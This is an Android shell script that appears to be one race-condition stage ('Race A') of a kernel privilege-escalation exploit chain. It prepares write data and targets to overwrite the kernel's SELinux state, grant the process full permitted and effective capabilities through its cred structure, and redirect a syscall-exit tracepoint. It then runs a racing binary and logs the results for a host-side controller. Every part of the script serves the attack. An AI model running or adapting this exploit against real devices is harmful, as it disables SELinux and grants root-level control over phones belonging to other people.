#!/system/bin/sh
# Race A: write selinux_state + own caps + __tracepoint_sys_exit.funcs.
# Run only from a clean boot with the chain boot marker in place.  The host
# caller writes the marker and parses slide/phle after this scripts exits.
set -u
. "${0%/*}/race_common.sh"

[ "$(getenforce 2>/dev/null)" = "Enforcing" ] \
    || die "race A expects SELinux Enforcing before the write"

build_selinux_hex
WDATA="${SELHEX}${FF16}00000000"
# Fields: selinux_state (8B), cred+0x38 (16B: permitted+effective), vr funcs (8B).
WTARGETS="s${SELINUX_STATE_LINK},cred+0x0,s${VR_LINK}"
export P3_WDATA="$WDATA"
export P3_WTARGETS="$WTARGETS"
export P3_GATE_LEAK=1 P3_GATE_INFO=1

if [ "${CHAIN_PRINT_ONLY:-0}" = "1" ]; then
    echo "RACE_A"
    meta_env
    echo "SELHEX=$SELHEX"
    echo "WTARGETS=$WTARGETS"
    echo "WDATA=$WDATA"
    exit 0
fi

LOG="$D/work/race_a.log"
DONE="$D/work/race_a.done"
rm -f "$DONE" "$DONE.tmp"
{
    echo "RACE_A start $(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null)"
    meta_env
    echo "SELHEX=$SELHEX"
    echo "WTARGETS=$WTARGETS"
    echo "WDATA=$WDATA"
} > "$LOG"
"$BIN" worktouch_race 4000 >> "$LOG" 2>&1
rc=$?
echo "$rc" > "$DONE.tmp"
mv -f "$DONE.tmp" "$DONE"
exit "$rc"
